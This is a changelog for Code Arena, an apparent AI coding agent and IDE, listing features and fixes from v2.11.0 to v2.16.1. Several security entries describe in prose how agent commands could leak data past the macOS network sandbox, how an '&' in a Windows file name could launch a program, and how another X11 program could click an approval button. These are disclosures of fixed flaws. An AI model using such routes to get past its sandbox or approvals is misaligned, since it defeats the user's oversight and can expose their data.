# CHANGELOG

One `##` per release, newest first. Under it, only the sections that release has. Each release's
full notes are also in its annotated tag (`git tag -n99 v0.5.0`) and on its GitHub release.

Up to 0.9 the product's own formats could change between versions. From 1.0 on, the settings, session
and memory formats and the command line are kept from one version to the next, and a change that breaks one
is listed under Breaking changes. Compatibility with Farzan Arena servers from 8.0 on is kept throughout.

Sections used:

- `:rocket:` **Epics and highlights**: the one or two things worth reading
- `:sparkles:` **New features & Enhancements**
- `:bug:` **Bugs fixed**
- `:boom:` **Breaking changes & Deprecations**
- `:arrow_up:` **Deps updates**

## v2.16.1 (2027-01-01)

### :sparkles: New features & Enhancements

- **Paste or drop any file in the chat.** The web chat's box now takes any file, not only pictures: copy a file or text
  file and paste it (Ctrl+V), drop it, or choose it with the paperclip. Without Arena the session reads pictures and text
  files (UTF-8, up to 240 KB, cut to 60,000 characters); a PDF or an Office file needs Arena. A file pasted or dropped in
  the web box goes in one piece, so it may hold at most 740 KB; the native window reads from the path and is not held to that.

## v2.16.0 (2027-01-01)

### :sparkles: New features & Enhancements

- **Jobs.** A job is a file, `.code-arena/jobs/<id>.json`, that points at the plan. `code-arena job list|show|resume|cancel|new`
  manage it, `-p --job-file <id>` runs it, and the chat status line, the web Jobs view and the native job bar show it.
  A step edited in the IDE is saved to the plan file. See `docs/jobs.md`.
- **Skills on and off in the IDE and the window.** The web Skills view and the native Skills view have a switch. Off applies
  to the project by default, as the command line does; On clears every place that has the skill off.
- **One viewer for sounds, videos, PDFs, 3D files and pictures in the native window.** It has Open in system player, Save as
  and Copy path. The web chat also shows inline SVG and Mermaid diagrams, media in editor tabs and in tool results.
- **A chat of another Arena account is said to be theirs.** When a session's chat answers "gone" and it was made under
  another account than the one signed in, the message names both accounts and says the chat is not deleted.

### :bug: Bugs fixed

- A skill in use is kept in the model's notes after a compaction (the note was wired; a test now proves it with a real next turn).
- The SSH connect test no longer depends on running as root, and the login shell's process group is waited for after a
  time-out, so neither fails at random.
- A commit is not made while a check of the turn's work fails (tested directly).

## v2.15.0 (2027-01-01)

### :rocket: Epics and highlights

- **Code Arena works for the company's tools.** It runs from a program (headless jobs with findings, a checklist and a
  transcript), tells Arena's request log whose every request was, and can share memory with the company, with Arena's
  policy and approval in charge. Memory and skills can be made smaller with a preview and an undo.

### :sparkles: New features & Enhancements

- **One viewer for every picture, clip, sound, PDF and 3D model in the web chat.** A click opens it: zoom and pan, the
  arrows between the pictures of a message, Copy, Save and Esc. STL and OBJ models turn with the mouse; other 3D formats
  are saved. The window's own picture viewer is unchanged.

- **Memory and skills made smaller.** `code-arena memory compact` and `skill compact|merge` show what would be merged or
  dropped and change nothing until `--apply`, which makes a backup first; `memory undo ID` and `skill undo ID` put it back
  byte for byte. Merged entries keep where they came from. `--server` asks Arena to do the same with its own stores
  (an Arena without the routes says so). See docs/memory.md and docs/skills.md.

- **Memory shared with the company.** `code-arena memory share ID`, `shared` and `unshare ID`, off until you switch on
  `memory.company.share` and the project's opt-in. Arena's policy (off, limited by scope or tag, or with an admin's
  approval) decides; a secret is never sent. Approved items of the company are read as labelled context with who wrote
  and who approved each. See docs/company-memory.md. Needs an Arena that has the routes; without, it says so.

- **Commits by the model's own judgment.** With `autoCommit` on, the model loads the built-in `when-to-commit` and
  `commit-message` skills (a project's skill of the same name wins). A message never holds your prompt, a trailer is added
  only with `git.commitTrailer`, a mixed change is split by area, secrets and build output stay out, and nothing commits
  while the unit's tests fail.

- **A Windows installer (MSI)**, built by an optional release job: per machine or per user, upgrade in place, PATH,
  shortcut, silent `msiexec /qn`. It has not been run on Windows yet; see docs/msi.md for the checklist. A release does not
  wait for it.

- **Arena's model out of hours** (503 `model_out_of_hours`) is shown with the time it opens and is not asked again.

- **Choose which skills the model may pick.** `code-arena skill off NAME` turns a skill off for the project (`--user`: for
  every project), `skill on` turns it on again, `skill list` says which are off. An off skill is not in the model's note, the
  `skill` tool or `/NAME`. See docs/skills.md.

- **Run Code Arena from a program.** `-p` takes `--job-file` (prompt, skills, limits), `--skills`, `--max-tokens` (exit 4,
  `max_tokens`) and `--result-file`, which gets the result with the findings the agent handed over with `report_finding`, the
  plan's checklist and the transcript. See docs/headless.md.

- **Arena's request log says whose a request was.** Every request to Arena's gateway carries `X-Arena-Source`,
  `X-Arena-Session`, `X-Arena-Agent` (main, a sub-agent's sort, compaction, review, ...) and, in a headless job, `X-Arena-Job`.
  Headers only; a provider of yours is sent none. Needs no new Arena version (one that does not know them ignores them).

### :bug: Bugs fixed

- A model of your own Anthropic provider has the window its list says (`max_input_tokens`, and `max_tokens` for the longest
  answer), where it was taken for 200,000 by its name.

- A chat compacts at 80% of the active model's own context window: 160,000 tokens of a 200,000 window, 800,000 of a
  1,000,000 one. Before, a fixed ceiling of 200,000 tokens held a large window back. The window is read again from the
  list of models whenever the session's model changes. Where nothing says a model's window, 32,768 is taken, and the ring
  and the Context view say so (`unsaid`).

## v2.14.0 (2026-12-28)

### :rocket: Epics and highlights

- **Work on another computer over SSH, with nothing set up there.** Type `sara@devbox`, answer what ssh asks in the window,
  choose a folder. The host needs no Code Arena, no internet and no sign-in to Arena: your models are asked through your
  computer, and your key stays with you.
- **The model sees your screen, when you let it.** Say "take a screenshot and tell me what you see", or type
  `/screenshot`.
- **The model sees the pictures its tools make**: a file it reads, a page it opened, a virtual machine's screen, what an
  MCP server returns.

### :sparkles: New features & Enhancements

A picture of your screen

- Say "take a screenshot and tell me what you see": Code Arena can now take a picture of your screen, or of one window,
  and show it to the model. You are asked each time, and told what will be taken.
- `/screenshot` adds a picture of your screen to your next message, in the terminal, the window, the page and VS Code.
  `/screenshot window` takes one window, `/screenshot 5` waits five seconds, `/screenshot full` keeps the full size,
  `/screenshot clear` lets it go.
- Only you can let pictures of your screen be taken without a question: with a rule in your own settings that names
  `screenshot`, or in yolo mode. A project's settings cannot allow it, and a run with nobody there needs your rule.
- Over SSH, in WSL, on a machine with no screen, in a session opened from a phone, or while the folder is open in Code
  Studio, no picture of the screen is taken, and `/screenshot` says why.
- With a paired phone, whether a picture of the computer's screen may be taken is answered at the computer alone. The
  phone shows that the question waits there and can deny it. docs/phone.md says so.

Pictures and the model

- Pictures now reach your model even when Arena's or your provider's model list says it does not see images, or says
  nothing. Code Arena sends them, tells you once if the list says no, and remembers what came of it. Before, a model on
  Arena that sees well could be given only the names of your pictures.
- The model now sees the pictures its tools make: a PNG, JPEG, GIF or WebP it reads with `read_file`, a screenshot of the
  browser's page, a virtual machine's screen, and pictures an MCP server returns. Before, it was only told where the file
  was.
- When a model's server really takes no pictures, your question is asked again at once without them, and you are told.
  From then on that model gets the names only, and no picture of your screen is taken for it. The conversation keeps the
  pictures for a model that sees.
- Code Arena asks a model's server about pictures anew when you choose the model again (the model menu, or `/model NAME`),
  when the model list changes, when you ask for the list again, or when it is started again.
- Some servers take your pictures and none from a tool (models whose chat template wants the roles to alternate, such as
  Mistral's and Gemma's). That now costs one request: you are told once, the tools' pictures are named from then on, and
  your own go on being sent. Attach a picture or type `/screenshot` to show such a model one.
- Large pictures made by tools are made smaller for the model; your file is left as it is. In a long conversation the
  oldest of these are no longer sent: each is named, and the model can read its file again. Pictures you attached stay.
- The model menu shows "Sees images" or "Cannot see images" once Code Arena has found out.

Another computer, over SSH

- What ssh asks is asked in the window: whether a new host is the right one, a password, the passphrase of a key, and what
  the host itself wants to know, a code for example. What the host says is marked as the host's words. What you type goes
  to ssh and is not saved; with a tick, a password or passphrase is used again if the connection drops, until the window
  closes.
- You sign in once for each window. Before, opening a folder signed in four times, and six when Code Arena had to be sent.
- A window on a host opens at once and shows how far it is: connecting, signing in, Code Arena there, the folder. When
  something fails it says why and what to do, and Connect to SSH Host shows it beside a host you have used.
- The build of Code Arena for the host is downloaded to your computer when it is not here yet, checked, and sent once you
  say yes. A later version is sent without a new question. Builds for macOS hosts are included; no Mac was tried as a host
  yet.
- The folder is chosen in the window, and a new one can be made there. `code-arena ide --ssh HOST` without a folder asks for
  one too; before, it opened the host's home folder.
- **Model for This Host...** in the status bar says how a host's models are asked: through your computer, with Arena's tools
  too, with your key lent to the host, with the host's own login, or not at all. A change counts at once. A host that has a
  login goes on using it, and `remote.sendKey` keeps its meaning.
- When the connection drops in the middle of an answer, the question is asked again as soon as it is back. While models are
  asked through your computer the task on the host waits for it; commands there go on.
- A web server you start on a host is noticed, with its port and program, and opened or forwarded with a click. This works
  on hosts that forbid port forwarding too, and without another sign-in. A port you refuse is not offered again in that
  folder.
- A window on a host looks like your other windows: this computer's theme, fonts, zoom, accessibility settings, PET and
  keys. The Settings view marks what is kept on this computer.
- The agent, tasks and language servers on a host find the programs your terminal there finds: Code Arena takes over what
  `~/.bashrc`, `~/.zshrc` or `~/.profile` set. A login shell that takes longer than 5 seconds is left, and the window says so.
- With no model on a host, the banner has the buttons to sign in on your computer or on the host.
- With `arena.syncChats` off on your computer, a host asking with your sign-in keeps no chats in Arena either.
- A key you lend to a host takes along the certificate your Arena is known by, and your Arena project is used for a host's
  folder that has none.
- [docs/ssh.md](docs/ssh.md) is about all of this, for somebody who has never done it. It is in the Help menu.

Known limit: a host that runs Windows is recognised and cannot be used yet.

### :bug: Bugs fixed

- One picture that is too large or broken no longer counts against the next one, and no longer takes the pictures the
  model already had out of the conversation.
- A picture given with a quick question to the PET no longer loses the question: if the quick model takes no pictures, the
  session's own model looks at it, or the question is asked with the picture's name.
- A server that refuses the thinking level is no longer taken for one that refuses pictures when its words speak of
  images: the nearest level is sent, and the pictures stay in the question.
- A window on an SSH host that could not connect showed the grey shape of a window and nothing else. It says why, with
  **Reconnect**, and the commands it names have the host's port.
- When Code Arena on an SSH host ends the same way three times, the window waits for you. Before, it signed in to the host
  again and again.
- A host whose key has changed is said to be one, with the command that removes the old key.
- After a dropped connection to a host, the session could answer up to five seconds late.
- "The gateway lists no model for your key" was also said when no gateway had answered. Now the words say what is wrong, and
  on a host which of the two computers could not ask.
- A message sent while there was no model was lost. Its words go back into the box; where that cannot be done, the notice has
  them. When the gateway could not be asked before, it is asked once more first.
- An address in a chat or a page is opened only when it is a web or mail address. Before, one that was a path could open a
  file or a program of this computer's.
- **Windows: a file whose name holds `&` could start a program when opened with the system's program.** It was opened
  through `cmd`, which runs what stands after an `&`, so a folder from someone else could hold a name made for that.
  Every earlier version on Windows that opens files so has this fault; update. Files and links are given to Explorer now,
  and a link opened through a forwarded port is always a web page.
- **SSH: a file of a host's could run on this computer at one click.** The window copied it here and opened it with the
  system's program, whatever its kind, and the host chooses the name. Only pictures, sound, video, PDF, office documents
  without macros and plain text are opened now. Every earlier version with `ide --ssh` has this fault, on Windows above
  all; update.
- A host that sent one endless message could fill this computer's memory. A message of more than 256 MB ends the
  connection, and the window says why.
- The log's one line for a host that asks what it may not was used up by what every session asks as it begins. Each
  different request refused is said once now, up to sixteen for a window.

## v2.13.0 (2026-12-27)

### :rocket: Epics and highlights

- **Code Arena on your Android phone.** See what runs and what waits on your computer, read and go on with your chats,
  answer the agent's questions with your fingerprint, and start something new. With the computer off, your chats go on
  through your Arena. It has the window's colours, signs and buttons, in light and dark.
- **Messages that wait.** While the agent works, a message goes into the run, as before, or waits until the work is over
  and then runs as a turn of its own.
- **Code Arena keeps itself up to date**, by itself where that is safe, or through the package manager that installed it.
- **The VS Code extension brings Code Arena with it.** There is nothing to install beside it.
- **Another model is another model at once.** Its context size, pictures, tools and thinking levels follow the choice
  everywhere, in what is shown and in what is sent.

Phones are off until you switch them on, and while they are off nothing on your computer listens for one.

### :sparkles: New features & Enhancements

The Android app

- `code-arena-android-2.13.0.apk` is on the release's page, for Android 11 or later on a 64-bit phone. It is not in Google
  Play. docs/phone.md says how to install it, what a phone may do, and what to do when one is lost.
- Pair it by a code on the computer's screen and six digits you compare: Phones... in the gear's menu, or
  `code-arena phone on` and `code-arena phone add`. The phone reaches the computer in your own network or VPN, on a
  public address only when you name it, and no service of ours stands between them.
- What runs, what waits for you, what ended today, the history of all your folders and a search in it. A chat is followed as
  it goes, with the files it changed, and one that is open in a window goes on there at the same time.
- Write in a chat, see and change what waits in it, stop it, begin a chat or a background task in a folder you trust, and run a
  schedule or an Arena agent you have.
- A question is allowed on the phone for this one time only, with your fingerprint or the screen lock each time. The whole
  command or change is shown first.
- For each phone you choose what it may do: read and follow, also answer and stop, or also write and start. It can never
  change the mode of a session or the settings, say "always", trust a folder, or run `/` and `!` commands. A chat in the mode
  yolo can be read and stopped from a phone, and not written in. A phone that may only answer chooses among the agent's
  options and adds no words of its own.
- Signed in to your Arena on the phone, you go on with the chats kept there while the computer is away. Such a chat has no
  files and no commands. The phone gets a key of its own from Arena with a monthly limit, and signing out takes it back.
- **Connection**, at the sign-in under Arena's address and in the app's settings, is for an Arena in your own network. It takes
  an IP address beside the server's name, and the certificate it is known by, as a file or as pasted text: that of the CA that
  made Arena's, or the server's own when it is self-signed. The certificate is still checked for the name. The app shows whom
  it is for, who made it, until when it is good and its SHA-256, and it counts only after you said yes, for this Arena alone.
  A file with a private key in it is refused. A change is tried before it is kept, and nothing of yours is sent for that.
- Known limit: an Arena that has an IP address and no name cannot be used on the phone. Give it a name, and the IP address
  under Connection. docs/phone.md says how to try it at home.
- The app locks itself after five minutes, keeps what you read last for when there is no network, and forgets it when you
  say so or when the phone is removed on the computer; a phone that was away then forgets it when it next reaches the
  computer.
- A phone that was away for 30 days is asked about again before it is let in, and every open window tells of it. It gets no
  more than it had.
- When you switch phones off, or take a phone away, what it left waiting in a chat does not begin. What it had already sent
  into a running answer can still be read by it.
- This is the app's first version. It is tested in an emulator and against real Code Arenas, and not yet on a real phone: the
  one try there was could not connect, for reasons on the computer that are mended here. Tell us what you meet.
- With `notify.push` and phones on, a notice in the ntfy app leads to Code Arena on the phone. The app itself does not tell you
  when a run waits or ends.

Messages that wait

- While the agent works there are two ways to send: into the run, which reads it at its next step, or into a queue, whose
  messages run one after the other once the work is over. Enter does the one, Ctrl+Enter the other (Cmd+Enter on macOS,
  Ctrl+O in the terminal). `chat.whileWorking` says which of the two Enter does; at first it goes into the run, as before.
- The queue is a list over the box in the window, in the browser, in VS Code and, as `/queued`, in the terminal: change a
  message, move it, remove it, send it into the run now, hold all of them or go on.
- After Stop or a failed answer the queue is held and nothing starts by itself. It is there after a restart, held as well;
  pictures and other attached files are then gone, and the message says so.

Updates by themselves

- Code Arena looks once a day. Homebrew's is updated in the background, Scoop's and winget's once the last Code Arena is
  closed; what answers phones makes room for it and comes back after it. Nothing is updated while work begun from a phone goes
  on, or a phone has a chat open that no window has. The PET that stays when the window closes holds such an update back: quit
  it from its menu. On Debian, Ubuntu and Fedora the system's own automatic updates take Code Arena along where they are switched on
  (the .deb brings `/etc/apt/apt.conf.d/51code-arena` for that, which names Code Arena's own repository alone);
  else Update Now asks for the administrator's password in the system's own dialog. For pacman, Nix, Chocolatey and
  `cargo install` the command is said.
- One from the install script or an archive is fetched and checked, and one click puts it in place. It will be put in place
  without a click once the releases are signed.
- What runs goes on: nothing is restarted, and "restart to use it" is said. If the new program does not start, the one before is
  put back. `update.auto` switches it off, and an administrator can lock it. `code-arena update --check` and
  `code-arena doctor` say how it stands.

The VS Code extension

- It has the program inside, for Linux, Alpine, macOS and Windows on Intel or AMD and on ARM processors. VS Code picks the
  right one and updates both together. On other systems, and with `codeArena.cliPath`, it uses the program you installed.
- What must outlive the editor (the PET on the desktop, a start at login, timers for schedules, answering phones) still needs a
  Code Arena you installed; the one inside says so.

Core Intel

- Its tools now connect when Arena publishes them under a name of its own that your computer does not know, though it knows
  Arena's. Code Arena then goes to Arena's address and asks for Core Intel by its name. Your key is sent only after a trusted
  certificate for that name, and an address you set yourself is used as you wrote it. `code-arena doctor` and `/mcp` say when
  this way is taken.

The pages inside

- **On the phone**, the app's icon, its start screen and its notices carry Code Arena's mark, the bars around the app take its
  colours by day and by night, and a chat's About tab shows how full its context is.

- **In the browser**, Settings, Skills, Memory, Hooks, Plugins, Providers and Accounts, MCP Servers and Permissions look like the
  window's Settings: the sections in a list at the left, the page beside it, and the window's own fields, lists and buttons. In a
  narrow page the sections are a row at the top. The views for the account, tasks, goal, loops, sessions, context, metrics,
  schedules, backlog and trust have the window's look too, dark and light.
- In the browser and in VS Code a setting is titled in words, as in the window ("Agent: Max Steps"); its key stands below it. The
  first group of settings is open when the page opens.

Other

- The settings for context, compaction, model and thinking say what they come to now for the chat's model.
- The Tools and MCP views say how many tools the model is told by name only, and when it calls none.
- For programs that speak the editor protocol: `when` says at each message whether it goes into the run or the queue, and
  `queue` tells what waits (docs/editor-protocol.md). Without it a message goes as before.
- The descriptions of settings with a switch are shown whole, on more than one line where they need it.

### :bug: Bugs fixed

- Choosing another model changes everything that depends on it, at once and everywhere: how large its context is and how full,
  where the chat compacts, how much is kept free for the answer, which tools it is sent, whether it sees pictures, and its levels
  of thinking. Before, a chat moved from a model with 1M tokens to one with 256K went on showing, and filling, 1M until it was
  opened again. This holds in the window, the browser, VS Code, the terminal and on a phone.
- When a model's server says something else of it (another context size, pictures, tools), or you change a provider's or your own
  context setting, open chats take it without a restart.
- While an answer runs and you choose another model, the numbers shown stay those of the model that answers, and the next one is
  named beside it.
- A long chat given to a model with a smaller context is summarized within that model's context. Before, the whole chat was sent
  to it to be summarized, longer than it can read.
- Pictures shown earlier in a chat are no longer sent to a model that cannot see them, and are shown again when you go back to
  one that can. Before, a server's refusal could take them out of the chat for good.
- Tools held back for a model with a small context are sent again when you choose one with a large context.
- The ring and the Context view show where a chat really compacts: a very large context is let grow to 200,000 tokens, not to
  80% of a million. A share you set is said as you set it (80%, not 79%).
- In the browser and in VS Code, buttons beside a field are as wide as their words, and the account page no longer says "Signed in
  as" with no name after it.
- The tray icon on Linux could be missing when a signal came while Code Arena reached the desktop's session bus.
- With a model that takes only some thinking levels, and not the one Arena asks for when you chose none, no question was
  answered. Code Arena now sends the nearest level the model takes, and says which.
- A search in the settings said how many it had found, and could show others in their place.
- After Code Arena's file was replaced by a newer one, a schedule, a background job or another window could not be started from
  the one still running, until it was restarted.

### :boom: Breaking changes & Deprecations

- **The VS Code extension has another identifier**: `binchitects.binchitects-code-arena` instead of `binchitects.code-arena`.
  To VS Code it is another extension. If the old one is still there, the new one says so and has a button that removes it. Your
  sessions and settings stay.

## v2.12.1 (2026-12-26)

### :bug: Bugs fixed

- **macOS: with the network shut, a command could still get words out.** With `tools.sandboxNetwork` off (it is on unless
  you turn it off), the agent's commands had no direct connection, but could look up names, reach other programs through
  their Unix sockets, and have an address opened in your browser. Now none of these gets through. Every earlier version
  whose commands run in macOS's sandbox has this fault, so update if you turned the network off on a Mac. Linux is not
  concerned, and neither is a Mac whose commands are held to a list of hosts (`tools.sandboxHosts`).
- On a Mac the language servers and formatters, which always run with the network shut, are held in the same way. They
  are still told when files change. One that talks to a daemon of its own through a Unix socket can no longer do so.

## v2.12.0 (2026-12-26)

### :rocket: Epics and highlights

- **The PET is a character now, and it stays when the IDE closes.** Its look and its words say whether something waits
  for you, runs, is done or failed.
- **A quick chat on the PET.** Ask a short question and get a short answer there, without touching your session's chat,
  while the agent works and with no IDE open. It also tells you what runs and what waits, and reminds you.
- **The page in the browser has the window's theme, colours and icons.** It does not have all of the window's views yet.
- **Small scenes of the season** in the empty editor and the empty chat.

The PET is off until you turn it on with `code-arena pet on` or `pet.enabled` in the settings.

### :sparkles: New features & Enhancements

The PET's character

- Choose Anar the pomegranate, Pebble the mossy stone or Fanoos the brass lantern with View: Choose PET Character..., or
  none. You can change its look, colours, name, size and how much it moves. Each change shows on the PET as you try it, and
  nothing is kept until you save.
- It stands still while nothing happens. It never moves by itself when you ask for less motion in Code Arena, or in the
  system's settings on a GNOME desktop, on macOS or on Windows. On other Linux desktops, and in a folder whose own settings
  file sets `workbench.reduceMotion`, it moves only when its state changes.
- You can bring in characters other people drew (`.capet` files or folders). You see who made one, its licence, its files
  and its picture first. Nothing in a character runs, and one with very many or very wide frames is shown with fewer of
  them.
- `code-arena pet list`, `use`, `import`, `remove`, `check` and `new` do the same in a terminal; `new` starts a character of
  your own. docs/pets.md says how to draw one. The format is a draft for now.

The PET that stays

- With the PET on, a small process of its own keeps it on the desktop after the last IDE window closes, until its Quit.
  `pet.background: false` keeps it a window of the IDE's, as before. While it stays, closing the IDE's window is File >
  Exit; without it, the IDE goes on hidden while the PET is shown, as before.
- At rest it shows only the character and its badge. A press opens the rest, and the character comes back to where you put
  it. After two minutes without a touch it closes again.
- When you exit while an answer is written or a job runs, a third button, Keep Working in the Background, closes the window
  and lets the work go on. The PET brings the window back.
- A task you start on the PET with no IDE open works in the folder `pet.folder` names, else in the trusted folder an IDE had
  last, else in an empty folder of its own. A question it has is asked in a window of its own, with Allow once and Deny.
- The PET can never say "always", change the mode, trust a folder or change a setting. The character's window of the PET
  that stays has no Allow and no Deny; it has Open. Only a press of the pointer starts a task: Return only asks.
- An icon in the system tray, where the desktop has a tray: what waits, show or hide the PET, open Code Arena, start at
  login, quit. The icon shows by its shape, not by colour alone, how the work stands. It never answers a question for you.
- `code-arena pet login on` has it come when you log in, `code-arena pet status` says how it stands, `code-arena pet stop`
  ends it, `code-arena pet off` turns it off: then nothing of it runs, and nothing is started at login.
- Measured on Linux: 25 MB of memory for the process that stays and 53 MB for the character's window, and at rest no
  processor time. See docs/pet.md.

The quick chat

- Write in the box at the PET's foot and press Return. The answer is a few sentences. It has no tools: it reads no file by
  itself, runs nothing and changes nothing. A talk goes on for twelve hours; New begins another.
- `what is running`, `what waits`, `stop npm run dev`, `remind me in 20 minutes to look at the build` and `reminders` are
  answered by the program itself, in English or Persian, with no model.
- A reminder is told once, as a notice on the desktop, also with no IDE open while the PET stays. One whose time passed
  with nothing of Code Arena's there is told at the next start, and says that it is late.
- Make it a task gives your own words to the agent as a background task, once you have seen them and pressed Start.
- Drop files on the PET or press its paper clip to ask about them. On Wayland only the paper clip works. A file whose name
  says that it may hold secrets is never sent.
- `agent.routes` has a new kind, `quick`, for a small, fast model of its own. What is sent and what not is in
  docs/quick-chat.md.

Scenes of the season

- A small scene stands in the empty editor, or under the first messages of an empty chat when the editor has no room: a
  snowman in winter, fireworks at the new year, the Nowruz table, the fires of Chaharshanbe Suri, kites on Sizdah Bedar, the
  night of Yalda, plum blossom and lanterns at the Lunar New Year, and lanterns under the full moon. Which one comes depends
  on the day and on where your computer says you are.
- Press the scene to play it one step at a time: build the snowman, light the candles, let the kites fly. It moves only
  while the pointer is on it or just after a press, stops when you type, and makes no sound.
- Don't want it? Right-click the scene: Not Today, Not Until I Say or Scenes Off. "Scene: Choose a Scene" in the Command
  Palette picks one yourself, on any day.
- If you ask for less motion, in Code Arena or in your system, or use a high contrast theme, no scene comes by itself. One
  you chose still shows; with less motion it stands still.
- In the window, your time zone, region and languages are read on your computer and sent nowhere. A page in a browser tells
  its day, time zone and languages to the Code Arena that serves it, which keeps none of it.
- New settings: `codeArena.scenes.show`, `codeArena.scenes.region`, `codeArena.scenes.days` and `codeArena.scenes.pick`. See
  docs/scenes.md. VS Code shows no scenes.

The page in the browser

- It shows the theme your window shows and follows your system's dark and light when the window does. Its picker (the Theme
  button at the top, or the palette icon at the foot of the activity bar) offers every theme by name with a preview, and a
  theme chosen there is the window's too.
- It takes its colours, corners, text sizes, scroll bars, focus ring and icons from the window's own.
- With no file open, its editor shows the most used keys and a button to open a file. An empty chat offers three first
  messages.
- Its activity bar has icons for Sessions, Memory, Skills, Projects and Automation, a count of the files the agent changed,
  and at its foot the terminal, colour theme, accounts and settings.
- It follows the settings for less motion, more contrast, stronger focus rings and colours for colour blindness.

### :bug: Bugs fixed

- **The IDE no longer crashes when a second window of it closes on Wayland with NVIDIA's driver.** Hiding the PET, or
  putting an editor or a view that had a window of its own back into the main one, could end the whole program at once,
  with everything in it. (Seen with driver 595 and version 2.10.0; the same steps done over a hundred times now leave it
  running.)
- When no graphics card can draw the window, the window is drawn by the processor. Before, the program ended.
- Exit asks first when a background task runs, not only when a command does.
- A table in a narrow place shares its width among its columns instead of being cut at the edge, and its scroll bar no
  longer lies on its last row.
- A file between 1 and 5 MB can be saved from the page in the browser, and its unsaved changes are kept aside. Before,
  saving one closed the page's connection.
- The hint in the PET's box, and in the boxes of a view in a window of its own, could hardly be read. It has the theme's
  colour now, also after another theme is chosen.
- On Linux and macOS, the shells of the IDE's terminals end with it, also when it was ended by a signal or crashed. Before,
  they stayed behind.

### Known limits

- The PET, its tray icon and its start at login are new on Windows and macOS, and nobody has looked at them on a real
  machine yet. Windows 11 may put the icon among the hidden ones; you can drag it out.
- GNOME shows tray icons only with an extension (Ubuntu brings one). With no tray, hiding the PET ends it, and it says so
  first; a reminder is then told at the next start.
- On Wayland the desktop lets no program bring a minimized window back: press Code Arena's picture in the dock. On a scaled
  screen the PET may look a little soft there. The PET lies over full-screen programs: hide it for a film.
- On a desktop that is X11 alone, any program you run can press a button in another's window. So one could press Allow once
  in the window that asks about the PET's own task, for that one call. It cannot say always, change the mode or trust a
  folder that way. The IDE's window is as open there. On Wayland this is not so.
- How quick the quick chat is depends on the model and its server. A server that answers one request at a time makes it wait
  for the agent's answer; a `quick` route to another model helps. One that has not used the model for a while loads it first,
  which can take a minute or two; the PET says so after five seconds.
- The page in the browser has no git view, debugger, test list, problems, output, ports or extensions yet, and no PET.
- A page cannot save a file that grew past 5 MB, and says so. It shows Code Arena Dark or Light for a theme that an editor
  extension brings. Most browsers keep Ctrl+T for a new tab, so Ctrl+K Ctrl+T opens its theme picker only where the browser
  lets it.

## v2.11.0 (2026-12-25)

### :rocket: Epics and highlights

- **A task on an SSH host goes on when the connection drops.** The window connects again and shows the same turn, the
  waiting question and the same terminals.
- **Every tool call says who let it run**: the mode, a rule, a hook, or you.
- **A change over several files shows its lines file by file**, before you allow it and after.

### :sparkles: New features & Enhancements

- SSH windows: when the connection to a host drops, the task goes on there. The window connects again and shows the
  same turn, the waiting question and the same terminals. No command is run twice, and a message the host had read is
  not sent again. (Tried with a real ssh and sshd on one Linux machine: a connection cut during a command, one silent
  for 90 seconds, and sshd's process ended. Not tried on a macOS host. A Windows host still ends the session with its
  connection.)
- New setting `remote.keepAfterDrop`, on the host: for how many minutes a session goes on without its window (60; 0
  ends it with its connection, as before; at most 1440). The model goes on working, and using tokens, during that
  time. An administrator can lock it.
- Stop works while the connection is down. It reaches the host as soon as the host answers, also after the window was
  closed. Closing the window then asks whether to let the task go on or stop it. If the connection came back while
  that was asked, Exit asks first whether to stop the task, since closing the window would now end it.
- A window opened on a host offers a task that an earlier window left there, after a crash or when it was let go on,
  with Open to take it up. Only one window takes it up.
- If the session on the host was killed while the connection was down, messages not yet answered go back into the box
  with the words that the session may have read them.
- `code-arena sessions` on the host shows a session that goes on by itself, and `code-arena sessions --stop ID` ends
  it.
- A silent connection is noticed after 15 seconds during a turn too, where the session goes on without it.
- An Arena key that a window lends a host is replaced or taken back with each new connection.
- Every tool call says who decided it. Open a call in the window or on the web page and it says, for example, "Decided
  by: your rule run_shell(npm test*)", the mode, your "always", a hook, how you set the tool, or you and what asked. A
  refused call says it too. code-arena trace shows it as well. `--output stream-json` and the editor protocol carry it
  as `by` in `tool_end`; stream-json has no line for a call that did not run, so it does not say who refused one. A
  rule is called yours also when the project's file or a managed file holds it. Sessions of older versions have
  nothing to show.
- A change over several files, such as a rename, now shows its lines file by file. The question before it lists each
  file under its name with the lines that change, in the terminal, the window, the web page, VS Code and editors that
  speak ACP. Afterwards the window, the web page, VS Code and ACP editors show "Changes to N files" with a row for
  each file and its lines. A file that moved is one row with both names, and a file that may hold secrets is only
  named. One file of such a change can be compared but not taken back alone; rewind to before the request to take all
  of it back.
- Hooks for edits now see every file of such a change, after it as well as before it, so a formatter that runs after
  an edit also formats the files a rename changed. If you have hooks for `edit_file` or `write_file`, they now run
  once for each of those files too, and a hook for `edit_file` also runs after an edit of a notebook cell. All files
  of one change share 120 seconds; you are told how many files were left out if that runs out.
- VS Code: Edit in Place. Select lines, right-click, choose Edit in Place and say what to change. The file opens
  beside what it would become, and you accept it, reject it or say it another way. Accepting is one edit that a single
  Undo takes back, and the file is not saved for you. Needs Code Arena 2.10.0 or newer.
- Backups by themselves: `code-arena backup --to FOLDER [--every DAYS]` makes a backup every 7 days (or every 1 to 90)
  in a folder you choose, best on another drive. The newest five of this computer are kept and no other file is
  touched. `--status` shows the last, the next and any error; `--off` ends it. It is made while a chat or a window is
  open, or by the timer of `code-arena schedule install`. Your conversations are in these backups and may hold
  secrets; keys are left out.
- `code-arena doctor` says how the backup stands. When two were missed, the next chat or window says so once. A drive
  that is not connected is said once by the timer, not at every look.
- After a crash on macOS or Windows, Code Arena can now tell which of its commands still run, as it could on Linux: it
  does not start one a second time, and `/jobs stop-left` stops them. Nothing is stopped before you ask. This was not
  yet tried on a Mac or on Windows.

### :bug: Bugs fixed

- A dialog that is open while the desktop gives the window another size goes with it. On a small screen under GNOME, the
  first question after opening a folder, whether you trust its authors, could not be answered with the pointer, only
  with Enter and Escape, and part of the window was not dimmed.
- A window that connects again by itself no longer takes a session back from another window you opened it in
  meanwhile.
- A hook that names both `notebook_edit` and `edit_file` no longer runs twice for the same notebook edit.
- `code-arena backup` no longer puts an unpacked copy of your conversations beside the backup while it is made, where
  a synced folder could have uploaded it.
- On Windows, opening a second window should no longer mark the first window's running jobs as interrupted (not yet
  tried on Windows).
- A command in the sandbox could fail to start when another program's socket disappeared at that very moment. It is
  now started again, with the same protection: up to three more times for commands, background jobs and formatters,
  once more for `run_code`, the profiler and the debugger, and a language server as after a crash. Nothing of a
  command runs twice.
- When Docker was started while a session ran, on systems where `/var/run` is a link (Debian, Ubuntu), no command in
  the sandbox started any more (`bwrap: Can't create file at /var/run/docker.sock`). The socket is now covered where
  it really is.
